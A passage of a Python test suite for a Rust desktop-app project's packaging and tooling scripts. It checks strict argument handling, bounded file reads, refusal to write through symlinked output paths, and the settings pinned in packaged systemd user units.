            r"target/release/([\w-]+)(?:\.exe)?", ci_text):
        if exe != pkg:
            problems.append(f"ci.yml: smoke exe {exe} != {pkg}")
    return problems


def test_smoke_scripts():
    scripts = {p.name: p.read_text() for p in
               sorted((ROOT / ".github/scripts").glob("*smoke*"))}
    check(len(scripts) == 2,
          f"two GUI smoke scripts (got {sorted(scripts)})")
    settings = (ROOT / "crates/app/src/settings.rs").read_text()
    cargo = (ROOT / "crates/app/Cargo.toml").read_text()
    ci = (ROOT / ".github/workflows/ci.yml").read_text()
    problems = smoke_problems(scripts, settings, cargo, ci)
    check(not problems,
          "smoke scripts pinned to settings.rs/Cargo/ci.yml"
          + (f" ({'; '.join(problems)})" if problems else ""))
    # The guard itself: renamed key/env/exe on the app side fails.
    drifted = settings.replace('"migration.wizard_done"',
                               '"migration.wizard_complete"') \
                      .replace('"CRABBY_SETTINGS_FILE"',
                               '"CRABBY_PROFILE_FILE"')
    fixture = smoke_problems(
        scripts, drifted,
        cargo.replace('name = "crabbyfiles"',
                      'name = "crabby-files"', 1), ci)
    check(len(fixture) >= 5,
          "smoke pin catches renamed key/env/package "
          f"(got {len(fixture)} problems)")


def test_repeat_root():
    # Every --root checker refuses a repeated --root (last-wins
    # would silently check a different tree than the first flag
    # named) and a flag-shaped --root value, both rc2 usage.
    checkers = [
        "android/check-android.py", "assets/check-icons.py",
        "brand/check-brand.py", "examples/check-examples.py",
        "packaging/aur/check-aur.py",
        "packaging/check-dependencies.py",
        "packaging/check-release-facts.py",
        "packaging/check-suite-catalog.py",
        "packaging/check-workspace.py",
        "packaging/macos/check-macos.py",
        "packaging/nix/check-nix.py",
        "packaging/windows/winget/check-winget.py",
        "packaging/windows/validate-iss.py",
    ]
    for rel in checkers:
        for args, label in (
                (["--root", ".", "--root", "."], "repeated --root"),
                (["--root", "--bogus"], "flag-shaped --root value")):
            r = run(["python3", str(ROOT / rel), *args])
            check(r.returncode == 2 and "Traceback" not in r.stderr,
                  f"{rel} refuses {label} rc2 "
                  f"(got {r.returncode})")
    r = run(["python3", str(ROOT / "packaging/windows/validate-iss.py"),
             "--iss", "a", "--iss", "b"])
    check(r.returncode == 2, "validate-iss refuses repeated --iss rc2")
def test_checker_bounded_reads(tmp):
    # A fifo or oversized file in the checked tree must refuse
    # cleanly (rc1, no traceback), never hang the checker or load
    # whole: every --root checker reads through a bounded
    # regular-file helper.
    root = tmp / "bounded-root"
    (root / "packaging/aur").mkdir(parents=True)
    os.mkfifo(root / "packaging/aur/PKGBUILD")
    try:
        r = subprocess.run(
            [sys.executable, str(ROOT / "packaging/aur/check-aur.py"),
             "--root", str(root)],
            capture_output=True, text=True, timeout=10)
        check(r.returncode == 1 and "non-regular" in r.stdout
              and "Traceback" not in r.stderr,
              "check-aur refuses fifo PKGBUILD rc1 without hanging "
              f"(got {r.returncode})")
    except subprocess.TimeoutExpired:
        check(False, "check-aur refuses fifo PKGBUILD rc1 without hanging")
    (root / "packaging/aur/PKGBUILD").unlink()
    (root / "packaging/aur/PKGBUILD").write_bytes(b"x" * (8 * 1024 * 1024 + 1))
    r = run([sys.executable, str(ROOT / "packaging/aur/check-aur.py"),
             "--root", str(root)])
    check(r.returncode == 1 and "exceeds" in r.stdout
          and "Traceback" not in r.stderr,
          f"check-aur refuses oversized PKGBUILD rc1 (got {r.returncode})")
    (root / "packaging/aur/PKGBUILD").write_bytes(b"\xff\xfe")
    r = run([sys.executable, str(ROOT / "packaging/aur/check-aur.py"),
             "--root", str(root)])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          f"check-aur refuses non-UTF8 PKGBUILD rc1 (got {r.returncode})")
    # The helper is present in every standalone checker.
    for rel in ("android/check-android.py", "assets/check-icons.py",
                "brand/check-brand.py", "examples/check-examples.py",
                "packaging/aur/check-aur.py",
                "packaging/check-dependencies.py",
                "packaging/check-release-facts.py",
                "packaging/check-suite-catalog.py",
                "packaging/check-workspace.py",
                "packaging/linux/check-shell-integration.py",
                "packaging/macos/check-macos.py",
                "packaging/nix/check-nix.py",
                "packaging/windows/store-listing/validate-store-listing.py",
                "packaging/windows/msix/test-msix.py",
                "packaging/windows/validate-iss.py",
                "packaging/windows/winget/check-winget.py",
                "tools/check-i18n-parity.py"):
        text = (ROOT / rel).read_text()
        # ".read_text(" not ".read_text()": a line-split
        # .read_text(\n) and a path.open("rb") both evaded the
        # old pin and hung on fifos in the checked tree.
        check("def read_text_bounded" in text
              and ".read_text(" not in text
              and ".read_bytes(" not in text
              and "path.open(" not in text
              and re.search(r"(?<![\w.])open\(path", text) is None,
              f"{rel} reads through the bounded helper only")

def test_app_manifest_args():
    # Exact argv shapes: extra/unknown args refuse rc2 before any
    # manifest load, and `generate <slug> extra` writes nothing.
    script = [sys.executable, "tools/app-manifest/app_manifest.py"]
    for args in (["check", "extra"], ["summary", "extra"],
                 ["check-generated", "extra"],
                 ["check-generated", "check-generated"],
                 ["generate", "files", "extra"], ["generate"],
                 ["--bogus"], ["check", "check"]):
        proc = run(script + args)
        check(proc.returncode == 2 and "Traceback" not in proc.stderr,
              f"app_manifest {' '.join(args)} refuses rc2 "
              f"(got {proc.returncode})")
    proc = run(script + ["check"])
    check(proc.returncode == 0,
          f"app_manifest check still passes (got {proc.returncode})")
    proc = run(script + ["check-generated"])
    check(proc.returncode == 0,
          "app_manifest check-generated drift gate passes on tree "
          f"(got {proc.returncode})")
    # The seeded false-green suite itself (proof19 wiring; it ran
    # nowhere before): rc0 alone is not proof -- an emptied file
    # runs 0 tests and unittest still exits 0, and an all-skipped
    # suite exits 0 too (both reproduced). Pin the test-count
    # floor (same floor as app_manifest.MIN_SELF_TESTS; raise both
    # together when adding tests) and a clean OK with no skips or
    # expected failures.
    proc = run([sys.executable,
                "tools/app-manifest/test_app_manifest.py"])
    ran = re.search(r"Ran (\d+) tests", proc.stderr)
    check(proc.returncode == 0 and ran is not None
          and int(ran.group(1)) >= 53
          and re.search(r"^OK$", proc.stderr, re.M) is not None,
          "seeded test_app_manifest.py suite runs >=53 tests, "
          f"clean OK, no skips (rc={proc.returncode}, "
          f"ran={ran.group(1) if ran else '?'})")
    # The app_manifest.py test entry guards the same false-greens
    # itself: fixture copies with an emptied or all-skipped suite
    # must refuse rc1, not report success on nothing.
    with tempfile.TemporaryDirectory(prefix="crabby-amtest-") as td:
        base = pathlib.Path(td)
        shutil.copy(ROOT / "tools/app-manifest/app_manifest.py",
                    base / "app_manifest.py")
        for label, body in (
                ("emptied", "# emptied\n"),
                # 53 skipped tests: at the floor, so only the
                # skip guard (not the count floor) can refuse it.
                ("all-skipped",
                 "import unittest\n"
                 "class T(unittest.TestCase):\n"
                 + "".join(
                     "    @unittest.skip('later')\n"
                     f"    def test_{i}(self):\n"
                     "        self.assertTrue(False)\n"
                     for i in range(53)))):
            (base / "test_app_manifest.py").write_text(body)
            proc = run([sys.executable,
                        str(base / "app_manifest.py"), "test"])
            check(proc.returncode == 1
                  and "Traceback" not in proc.stderr,
                  f"app_manifest test refuses {label} seeded suite "
                  f"(rc={proc.returncode})")
    # Generate destination guard: a symlinked generated/ component
    # or generated file must refuse before any write, so generate
    # never overwrites through a link (victim stays intact).
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "app_manifest", ROOT / "tools/app-manifest/app_manifest.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    names = ["website-page.json", "listing-metadata.json"]
    saved_apps_dir = mod.APPS_DIR
    try:
        _app_manifest_guard_cases(mod, names)
        _app_manifest_drift_cases(mod)
    finally:
        mod.APPS_DIR = saved_apps_dir


def _app_manifest_drift_cases(mod):
    # Generated-metadata drift gate + claims audit, on temp copies:
    # the gate itself is tested, not just trusted to pass on tree.
    import copy
    mod.APPS_DIR = ROOT / "apps"  # guard cases left it on a temp tree
    manifests, errors = mod.load_manifests()
    check(not errors and len(manifests) == 19,
          "app_manifest drift fixtures load the 19 real manifests")
    check(mod.check_suite_catalog(manifests) == []
          and mod.check_entry_points(manifests) == [],
          "app_manifest suite-catalog + entry-point audit passes "
          "on tree (four documented naming-drift apps included)")
    catalog = (ROOT / "packaging/suite-apps.tsv").read_text()
    mutated = catalog.replace("\tcrabby-archive\tCrabby Archive\t",
                                "\tcrabby-archiver\tCrabby Archive\t", 1)
    check(mutated != catalog
          and any("archive" in e
                  for e in mod.check_suite_catalog(manifests, mutated)),
          "app_manifest audit fails when catalog binary drifts "
          "from the manifest crate")
    dropped = "\n".join(line for line in catalog.splitlines()
                          if not line.startswith("task-manager\t")) + "\n"
    check(any("tasks" in e
              for e in mod.check_suite_catalog(manifests, dropped)),
          "app_manifest audit fails when a manifest app has no "
          "suite catalog row")
    undocumented = copy.deepcopy(manifests)
    undocumented["archive"][1]["binary"]["crate_name"] = "crabby-archiver"
    check(any("no documented naming-drift" in e
              for e in mod.check_suite_catalog(undocumented, catalog)),
          "app_manifest audit fails on undocumented crate/package "
          "naming drift")
    no_entry = copy.deepcopy(manifests)
    no_entry["archive"][1]["binary"]["crate_path"] = "crates/core"
    no_entry["archive"][1]["binary"]["crate_name"] = "crabby-core"
    check(any("entry point" in e
              for e in mod.check_entry_points(
                  {"archive": no_entry["archive"]})),
          "app_manifest audit fails when the crate has no binary "
          "entry point")
    one = {"files": manifests["files"]}
    expected = mod.generated_files(manifests["files"][1])
    with tempfile.TemporaryDirectory(prefix="crabby-amdrift-") as td:
        base = pathlib.Path(td)
        apps = base / "apps"
        generated = apps / "files" / "generated"
        generated.mkdir(parents=True)
        mod.APPS_DIR = apps

        def write_pair():
            for filename, content in expected.items():
                dest = generated / filename
                if dest.is_symlink() or dest.exists():
                    dest.unlink()
                dest.write_text(content)

        write_pair()
        check(mod.check_generated(one) == [],
              "app_manifest drift gate passes on a fresh generated pair")
        (generated / "website-page.json").write_text("{}\n")
        check(any("drifted" in e for e in mod.check_generated(one)),
              "app_manifest drift gate fails on a stale generated file")
        write_pair()
        (generated / "listing-metadata.json").unlink()
        check(any("missing" in e for e in mod.check_generated(one)),
              "app_manifest drift gate fails on a missing generated file")
        write_pair()
        (generated / "extra.json").write_text("{}\n")
        check(any("extra file" in e for e in mod.check_generated(one)),
              "app_manifest drift gate fails on an extra generated file")
        (generated / "extra.json").unlink()
        victim = base / "victim.json"
        victim.write_text(expected["website-page.json"])
        (generated / "website-page.json").unlink()
        (generated / "website-page.json").symlink_to(victim)
        check(any("symlinked" in e for e in mod.check_generated(one)),
              "app_manifest drift gate fails on a symlinked generated "
              "file even when its bytes match")
        write_pair()
        (apps / "rogue" / "generated").mkdir(parents=True)
        check(any("no app.toml" in e for e in mod.check_generated(one)),
              "app_manifest drift gate fails on an app directory "
              "with no manifest")
        shutil.rmtree(apps / "rogue")
        shutil.rmtree(generated)
        generated.symlink_to(base, target_is_directory=True)
        check(any("symlinked" in e for e in mod.check_generated(one)),
              "app_manifest drift gate fails on a symlinked "
              "generated/ directory")


def _app_manifest_guard_cases(mod, names):
    with tempfile.TemporaryDirectory(prefix="crabby-amguard-") as td:
        base = pathlib.Path(td)
        victim = base / "victim"
        victim.mkdir()
        (victim / "website-page.json").write_text("keep\n")
        apps = base / "apps"
        (apps / "files").mkdir(parents=True)
        mod.APPS_DIR = apps
        check(mod.check_generate_destination("files", names) is None,
              "app_manifest generate guard allows a fresh destination")
        (apps / "files" / "generated").symlink_to(victim)
        check(mod.check_generate_destination("files", names) is not None
              and (victim / "website-page.json").read_text() == "keep\n"
              and not (victim / "listing-metadata.json").exists(),
              "app_manifest generate guard refuses symlinked generated/")
        (apps / "files" / "generated").unlink()
        (apps / "files" / "generated").mkdir()
        (apps / "files" / "generated" / "website-page.json").symlink_to(
            victim / "website-page.json")
        check(mod.check_generate_destination("files", names) is not None
              and (victim / "website-page.json").read_text() == "keep\n",
              "app_manifest generate guard refuses symlinked generated file")
        (apps / "files" / "generated" / "website-page.json").unlink()
        (apps / "files" / "generated" / "website-page.json").write_text("{}\n")
        check(mod.check_generate_destination("files", names) is None,
              "app_manifest generate guard allows regenerating regular files")
def test_tool_bounded_reads(tmp):
    # app_manifest + check-i18n-parity read tree files bounded:
    # a fifo manifest/catalog hung the tool forever, a huge file
    # loaded whole, non-UTF8 tracebacked. All refuse cleanly now.
    import importlib.util

    def load(name, rel):
        spec = importlib.util.spec_from_file_location(name, ROOT / rel)
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        return mod

    am = load("app_manifest_bounded",
              "tools/app-manifest/app_manifest.py")
    apps = tmp / "bounded-apps"
    (apps / "files").mkdir(parents=True)
    saved = am.APPS_DIR
    try:
        am.APPS_DIR = apps
        os.mkfifo(apps / "files" / "app.toml")
        _, errors = am.load_manifests()
        # Wording pin follows proof16's message ("symlinked,
        # non-regular, or hardlinked manifest"); the stale
        # "not a regular file" pin failed on main itself.
        check(len(errors) == 1 and "non-regular" in errors[0],
              "app_manifest fifo manifest refused, no hang")
        (apps / "files" / "app.toml").unlink()
        (apps / "files" / "app.toml").write_bytes(
            b"x" * (am.MAX_READ_BYTES + 1))
        _, errors = am.load_manifests()
        check(len(errors) == 1 and "exceeds" in errors[0],
              "app_manifest oversized manifest refused")
        (apps / "files" / "app.toml").write_bytes(b"\xff\xfe")
        _, errors = am.load_manifests()
        check(len(errors) == 1 and "Traceback" not in errors[0],
              "app_manifest non-UTF8 manifest is a listed error")
    finally:
        am.APPS_DIR = saved
    i18n = load("check_i18n_parity_bounded",
                "tools/check-i18n-parity.py")
    fifo = tmp / "bounded-catalog.rs"
    os.mkfifo(fifo)
    saved_catalogs = i18n.CATALOG_FILES
    try:
        i18n.CATALOG_FILES = [fifo]
        check(i18n.main() == 1,
              "check-i18n-parity fifo catalog refused rc1, no hang")
        huge = tmp / "bounded-huge.rs"
        huge.write_bytes(b"x" * (i18n.MAX_READ_BYTES + 1))
        i18n.CATALOG_FILES = [huge]
        check(i18n.main() == 1,
              "check-i18n-parity oversized catalog refused rc1")
    finally:
        i18n.CATALOG_FILES = saved_catalogs


def test_render_tools_strict(tmp):
    # Screenshot render tools take no arguments (suite takes app
    # names); a typoed flag must refuse rc2 before any cargo build
    # or render, and an unknown suite app must not silently
    # render nothing and exit 0.
    cases = [
        ["python3", "tools/render-compat-screenshots.py", "--bogus"],
        ["sh", "tools/render-density-screenshots.sh", "--bogus"],
        ["sh", "tools/render-os-screenshots.sh", "--bogus"],
        ["sh", "tools/render-applet-screenshots.sh", "--bogus"],
        ["sh", "tools/render-settings-screenshots.sh", "--bogus"],
        ["bash", "tools/render-scale-screenshots.sh", "--bogus"],
        ["bash", "tools/render-suite-screenshots.sh", "--bogus"],
        ["bash", "tools/render-suite-screenshots.sh", "nosuchapp"],
    ]
    for argv in cases:
        r = subprocess.run(argv, cwd=ROOT, capture_output=True,
                           text=True, timeout=60)
        check(r.returncode == 2 and "Traceback" not in r.stderr,
              f"{' '.join(argv[1:])} refuses rc2 "
              f"(got rc={r.returncode})")
    # A symlinked output component/destination must refuse rc2
    # before any build/render/write, never write PNGs through
    # the link into its target.
    import shutil
    fixtures = [
        # (script, shell, args, link relpath, victim file)
        ("tools/render-suite-screenshots.sh", "bash", ["mail"],
         "screenshots/apps/mail", "mail-light.png"),
        ("tools/render-density-screenshots.sh", "sh", [],
         "screenshots/density/light", "compact-desktop.png"),
        ("tools/render-os-screenshots.sh", "sh", [],
         "docs/screenshot-os-desktop-light.png", None),
        ("tools/render-applet-screenshots.sh", "sh", [],
         "screenshots/settings", "applet-advanced-light.png"),
        ("tools/render-settings-screenshots.sh", "sh", [],
         "screenshots/settings", "core-display-light.png"),
        ("tools/render-scale-screenshots.sh", "bash", [],
         "screenshots/apps/notes", "notes-scale100-light.png"),
        ("tools/render-compat-screenshots.py", sys.executable, [],
         "screenshots/compatibility", "light.png"),
        ("crates/crabby-compat/tools/render-depth-screenshots.py",
         sys.executable, [], "screenshots/compatibility",
         "depth-light.png"),
    ]
    for i, (script, shell, args, link, victim_name) in \
            enumerate(fixtures):
        root = tmp / f"render-guard-{i}"
        (root / "tools").mkdir(parents=True)
        dest = root / script
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy(ROOT / script, dest)
        victim = tmp / f"render-victim-{i}"
        if victim_name is None:
            victim.write_text("VICTIM")
            target = victim
        else:
            victim.mkdir()
            (victim / victim_name).write_text("VICTIM")
            target = victim
        link_path = root / link
        link_path.parent.mkdir(parents=True, exist_ok=True)
        link_path.symlink_to(target)
        r = subprocess.run([shell, str(dest)] + args, cwd=root,
                           capture_output=True, text=True,
                           timeout=60)
        intact = (victim.read_text() == "VICTIM"
                  if victim_name is None else
                  (victim / victim_name).read_text() == "VICTIM"
                  and len(list(victim.iterdir())) == 1)
        check(r.returncode == 2 and intact,
              f"{script} refuses symlinked output rc2, victim "
              f"intact (got rc={r.returncode})")
def test_release_facts_secondary_counts(tmp):
    # Mutation fixture: ARCHITECTURE/draft re-measure counts and
    # the second stacked gallery header were unpinned, so a
    # catalog/gallery landing could stale them silently.
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "check_release_facts",
        ROOT / "packaging/check-release-facts.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    root = tmp / "release-facts-secondary"
    (root / "docs/releases").mkdir(parents=True)
    (root / "docs/ARCHITECTURE.md").write_text(
        "**51 crates**, **2,127 screenshots**,"
        " **691 typed actions**\n")
    (root / "docs/releases/v0.2.0-draft-notes.md").write_text(
        "(2,127 PNGs on `main` at re-measure; catalog 691"
        " typed actions, suite 40 rows, 51 crates)\n")
    check(mod.secondary_count_problems(root, 691, 2127, 51, 40) == [],
          "release-facts secondary counts pass on matching fixture")
    check(mod.gallery_header_problems(
        "**2127 screenshots.** a\n**2127 screenshots.** b\n"
        "history **949 screenshots.** inline\n", 2127) == [],
        "release-facts stacked gallery headers pass, inline "
        "historical count exempt")
    (root / "docs/ARCHITECTURE.md").write_text(
        "**50 crates**, **2,120 screenshots**,"
        " **690 typed actions**\n")
    (root / "docs/releases/v0.2.0-draft-notes.md").write_text(
        "(2,120 PNGs on `main`; catalog 690 typed actions,"
        " suite 39 rows, 50 crates)\n")
    problems = mod.secondary_count_problems(root, 691, 2127, 51, 40)
    check(len(problems) == 7,
          f"release-facts secondary count mutations caught "
          f"(got {problems})")
    check(len(mod.gallery_header_problems(
        "**2127 screenshots.** a\n**2120 screenshots.** b\n",
        2127)) == 1,
        "release-facts stale second gallery header caught")


def test_checker_strict_args(tmp):
    # Bogus/repeated flags are usage errors (rc2), never silently
    # ignored -- a typoed flag must not run the default check,
    # and make-icon must not treat --bogus as an output dir.
    for cmd in (
        ["packaging/check-release-facts.py", "--bogus"],
        ["packaging/check-release-facts.py", "--self-test", "extra"],
        ["packaging/check-release-facts.py",
         "--self-test", "--self-test"],
        ["tools/check-i18n-parity.py", "--bogus"],
        ["tools/check-i18n-parity.py", "--strict", "--strict"],
        ["tools/make-icon.py", "--bogus"],
        ["tools/make-icon.py", str(tmp / "icons"), "16", "16"],
        ["tools/make-icon.py", str(tmp / "icons"), "99999"],
        ["tools/make-icon.py", str(tmp / "icons"), "1_6"],
    ):
        proc = run([sys.executable] + cmd)
        check(proc.returncode == 2 and "Traceback" not in proc.stderr,
              f"strict args rc2: {' '.join(cmd)}")
    check(not (ROOT / "--bogus").exists(),
          "make-icon created no --bogus output directory")
    # Render/smoke tools: argv was ignored entirely (render-depth
    # wrote PNGs on --bogus; macos-smoke dropped args past $2 and
    # empty/flag-shaped values fell through to defaults).
    proc = run([sys.executable,
                "crates/crabby-compat/tools/"
                "render-depth-screenshots.py", "--bogus"])
    check(proc.returncode == 2 and "Traceback" not in proc.stderr,
          "strict args rc2: render-depth-screenshots.py --bogus")
    for args in (["exe", "out", "extra"], [""], ["--bogus"],
                 ["exe", ""]):
        proc = run(["bash", str(ROOT / ".github/scripts/"
                                 "macos-smoke.sh")] + args, cwd=tmp)
        check(proc.returncode == 2,
              f"strict args rc2: macos-smoke.sh {args}")
    check(not (tmp / "out").exists() and not (tmp / "smoke-out").exists(),
          "macos-smoke refusals created no output directory")
    # macos-smoke output guard: a symlinked OUT dir or symlinked
    # log destination was appended/written through into its target.
    smoke = str(ROOT / ".github/scripts/macos-smoke.sh")
    victim = tmp / "smoke-victim"
    victim.mkdir()
    (victim / "keep.log").write_text("VICTIM\n")
    link_out = tmp / "smoke-link-out"
    link_out.symlink_to(victim, target_is_directory=True)
    proc = run(["bash", smoke, "exe", str(link_out)], cwd=tmp)
    check(proc.returncode == 2
          and (victim / "keep.log").read_text() == "VICTIM\n"
          and not (victim / "macos-smoke.log").exists(),
          "macos-smoke refuses symlinked OUT dir, victim intact")
    real_out = tmp / "smoke-real-out"
    real_out.mkdir()
    (real_out / "macos-smoke.log").symlink_to(victim / "keep.log")
    proc = run(["bash", smoke, "exe", str(real_out)], cwd=tmp)
    check(proc.returncode == 2
          and (victim / "keep.log").read_text() == "VICTIM\n",
          "macos-smoke refuses symlinked log, victim intact")
    for bad_out in ("//etc/smoke", "/etc/smoke"):
        proc = run(["bash", smoke, "exe", bad_out], cwd=tmp)
        check(proc.returncode == 2,
              f"macos-smoke refuses unsafe OUT dir: {bad_out}")
    proc = run([sys.executable, "tools/make-icon.py",
                str(tmp / "icons"), "16"])
    check(proc.returncode == 0
          and (tmp / "icons/crabbyfiles-16.png").is_file(),
          "make-icon valid invocation still writes the icon")
    # Output-destination guard: a symlinked icon file or output
    # dir must not be written through, and system/spelled output
    # dirs refuse before anything is created.
    victim = tmp / "icon-victim.png"
    victim.write_text("victim\n")
    link_out = tmp / "icon-link-out"
    link_out.mkdir()
    (link_out / "crabbyfiles-16.png").symlink_to(victim)
    proc = run([sys.executable, "tools/make-icon.py",
                str(link_out), "16", "24"])
    check(proc.returncode == 2
          and victim.read_text() == "victim\n"
          and not (link_out / "crabbyfiles-24.png").exists(),
          "make-icon refuses symlinked icon destination, "
          "victim intact, no partial set")
    victim_dir = tmp / "icon-victim-dir"
    victim_dir.mkdir()
    dir_link = tmp / "icon-dir-link"
    dir_link.symlink_to(victim_dir, target_is_directory=True)
    proc = run([sys.executable, "tools/make-icon.py",
                str(dir_link), "16"])
    check(proc.returncode == 2
          and not (victim_dir / "crabbyfiles-16.png").exists(),
          "make-icon refuses symlinked output dir")
    for bad_out in ("/etc/crabby-icons", "//etc/crabby-icons",
                    str(tmp / ".." / "icons")):
        proc = run([sys.executable, "tools/make-icon.py",
                    bad_out, "16"])
        check(proc.returncode == 2,
              f"make-icon refuses output dir {bad_out!r} rc2")
    proc = run([sys.executable, "tools/make-icon.py",
                str(tmp / "icons"), "16"])
    check(proc.returncode == 0,
          "make-icon regeneration over regular icon still works")
    # Default assets/icons: the components below the repo root
    # are checked too, so a symlinked assets/ is not written
    # through (a symlinked parent above the root stays fine).
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "make_icon", ROOT / "tools/make-icon.py")
    icon_mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(icon_mod)
    fake_root = tmp / "icon-root"
    (fake_root / "assets/icons").mkdir(parents=True)
    names = ["crabbyfiles-16.png"]
    check(icon_mod.check_out_destination(
              None, fake_root / "assets/icons", names) is None,
          "make-icon default guard allows a plain assets/icons")
    (fake_root / "assets/icons").rmdir()
    (fake_root / "assets/icons").symlink_to(
        victim_dir, target_is_directory=True)
    check(icon_mod.check_out_destination(
              None, fake_root / "assets/icons", names) is not None,
          "make-icon default guard refuses symlinked assets/icons")
    (fake_root / "assets/icons").unlink()
    (fake_root / "assets").rmdir()
    (fake_root / "assets").symlink_to(
        victim_dir, target_is_directory=True)
    check(icon_mod.check_out_destination(
              None, fake_root / "assets/icons", names) is not None,
          "make-icon default guard refuses symlinked assets/")


def _session_services_unit_problems(text):
    """Pin the packaged session-services user unit.

    The packaged default must stay --dry-run: Balanced idle
    defaults are nonzero and the activity seam may not be
    touched by anything yet, so a unit that silently enabled
    real blank/lock/suspend would be a safety regression."""
    problems = []
    exec_lines = [line for line in text.splitlines()
                  if line.startswith("ExecStart=")]
    if len(exec_lines) != 1:
        problems.append(f"expected one ExecStart, got {len(exec_lines)}")
    else:
        argv = exec_lines[0].removeprefix("ExecStart=").split()
        if not argv or not argv[0].endswith("/crabby-shell"):
            problems.append("ExecStart does not run crabby-shell")
        if "session-services" not in argv:
            problems.append("ExecStart missing session-services")
        if "--dry-run" not in argv:
            problems.append("packaged unit must default to --dry-run")
        seam = "%t/crabby-session/activity.seam"
        if "--activity-file" not in argv or seam not in argv:
            problems.append("ExecStart missing activity seam path")
        status = "%t/crabby-session/status.txt"
        if "--status-file" not in argv or status not in argv:
            problems.append("ExecStart missing status seam path")
        elif argv.index("--status-file") + 1 >= len(argv) or \
                argv[argv.index("--status-file") + 1] != status:
            problems.append(
                "--status-file must point at the runtime status seam")
    for needle in ("RuntimeDirectory=crabby-session",
                   "RuntimeDirectoryMode=0700",
                   "NoNewPrivileges=true",
                   "ProtectSystem=strict",
                   "WantedBy=graphical-session.target"):
        if needle not in text:
            problems.append(f"unit missing {needle}")
    # The family-gate auto-publish behavior must stay
    # documented in the unit: adding --family-child via
    # drop-in publishes the seam even under --dry-run unless
    # opted out, and login/lock need the env pointer. Pin
    # the comment tokens so the note cannot silently rot.
    for needle in ("--no-family-gate-publish",
                   "CRABBY_FAMILY_GATE_FILE",
                   "applets/family-gate.txt",
                   "--status --status-file %t/crabby-session/status.txt",
                   "counts-only status seam"):
        if needle not in text:
            problems.append(f"unit missing family-gate note {needle}")
    # ...but the packaged default itself must not opt out or
    # configure a child: publishing stays a drop-in choice.
    if exec_lines:
        argv = exec_lines[0].removeprefix("ExecStart=").split()
        if "--family-child" in argv:
            problems.append("packaged unit must not set --family-child")
        if "--no-family-gate-publish" in argv:
            problems.append(
                "packaged unit must not set --no-family-gate-publish")
    return problems


def test_session_services_unit(tmp):
    """Session-services packaged unit pins + mutation fixture.

    Fixture evidence only -- no systemd user session run."""
    unit = (ROOT / "packaging/linux/systemd"
            / "crabby-session-services.service")
    check(unit.is_file(), "session-services unit is packaged")
    if not unit.is_file():
        return
    text = unit.read_text()
    problems = _session_services_unit_problems(text)
    check(not problems,
          f"session-services unit pins hold ({problems})")
    mutated = text.replace(" --dry-run", "")
    check(_session_services_unit_problems(mutated),
          "dropping --dry-run from the unit is caught")
    mutated = text.replace("activity.seam", "other.seam")
    check(_session_services_unit_problems(mutated),
          "desyncing the activity seam path is caught")
    mutated = text.replace("--no-family-gate-publish", "--bogus")
    check(_session_services_unit_problems(mutated),
          "dropping the family-gate opt-out note is caught")
    mutated = text.replace(
        "activity.seam --status-file %t/crabby-session/status.txt",
        "activity.seam", 1)
    # The reader comment still names the seam, so only the
    # ExecStart pin can catch this mutation.
    check(_session_services_unit_problems(mutated),
          "dropping --status-file from the unit is caught")
    mutated = text.replace("status.txt", "other.txt")
    check(_session_services_unit_problems(mutated),
          "desyncing the status seam path is caught")
    mutated = text.replace("RuntimeDirectory=crabby-session\n", "")
    check(_session_services_unit_problems(mutated),
          "dropping RuntimeDirectory from the unit is caught")


def _foreground_producer_unit_problems(text):
    """Pin the packaged foreground-app producer user unit.

    The unit is opt-in (packaging/installing enables
    nothing, mirroring crabby-session-services.service):
    publishing a foreground identity turns the family gate
    from unchecked-unknown into a per-app verdict based on
    app-asserted WM_CLASS, so auto-enabling it would be a
    safety regression. ExecStart must publish to the exact
    seam the session-services loop reads by default, in
    watch mode at the planned cadence (15s, also pinned as
    foreground_producer::DEFAULT_WATCH_SECS in crabby-shell).
    """
    problems = []
    exec_lines = [line for line in text.splitlines()
                  if line.startswith("ExecStart=")]
    if len(exec_lines) != 1:
        problems.append(f"expected one ExecStart, got {len(exec_lines)}")
    else:
        argv = exec_lines[0].removeprefix("ExecStart=").split()
        expected = ["/usr/local/bin/crabby-wm",
                    "--publish-foreground-app",
                    "%h/.config/crabby/applets/foreground-app.txt",
                    "--watch-secs", "15"]
        if argv != expected:
            problems.append(
                f"ExecStart argv {argv} != planned {expected}")
    for needle in ("ExecStartPre=/usr/bin/mkdir -p "
                   "%h/.config/crabby/applets",
                   "After=graphical-session.target",
                   "PartOf=graphical-session.target",
                   "Restart=on-failure",
                   "NoNewPrivileges=true",
                   "ProtectSystem=strict",
                   "ProtectHome=read-only",
                   "ReadWritePaths=%h/.config/crabby",
                   "WantedBy=graphical-session.target"):
        if needle not in text:
            problems.append(f"unit missing {needle}")
    # PrivateTmp would hide the X11 filesystem socket in
    # /tmp/.X11-unix; its absence is deliberate and pinned.
    if "PrivateTmp=true" in text:
        problems.append("unit must not set PrivateTmp=true "
                        "(hides the X11 socket)")
    # The opt-in enable step and the plan/status surface
    # must stay documented in the unit so an operator can
    # discover them without reading source.
    for needle in ("systemctl --user enable --now "
                   "crabby-foreground-app.service",
                   "does not\n# install or enable",
                   "crabby-shell foreground-producer --plan",
                   "crabby-shell foreground-producer --status",
                   "CRABBY_SETTINGS_FILE",
                   "Wayland"):
        if needle not in text:
            problems.append(f"unit missing producer note {needle}")
    return problems


def test_foreground_producer_unit(tmp):
    """Foreground-producer packaged unit pins + mutations.

    Fixture evidence only -- no systemd user session run,
    no live X producer run."""
    unit = (ROOT / "packaging/linux/systemd"
            / "crabby-foreground-app.service")
    check(unit.is_file(), "foreground-producer unit is packaged")
    if not unit.is_file():
        return
    text = unit.read_text()
    problems = _foreground_producer_unit_problems(text)
    check(not problems,
          f"foreground-producer unit pins hold ({problems})")
    mutated = text.replace("--watch-secs 15", "--watch-secs 16")
    check(_foreground_producer_unit_problems(mutated),
          "desyncing the watch cadence is caught")
    mutated = text.replace(" --watch-secs 15", "")
    check(_foreground_producer_unit_problems(mutated),
          "dropping watch mode (one-shot publish) is caught")
    mutated = text.replace("applets/foreground-app.txt",
                           "applets/other.txt")
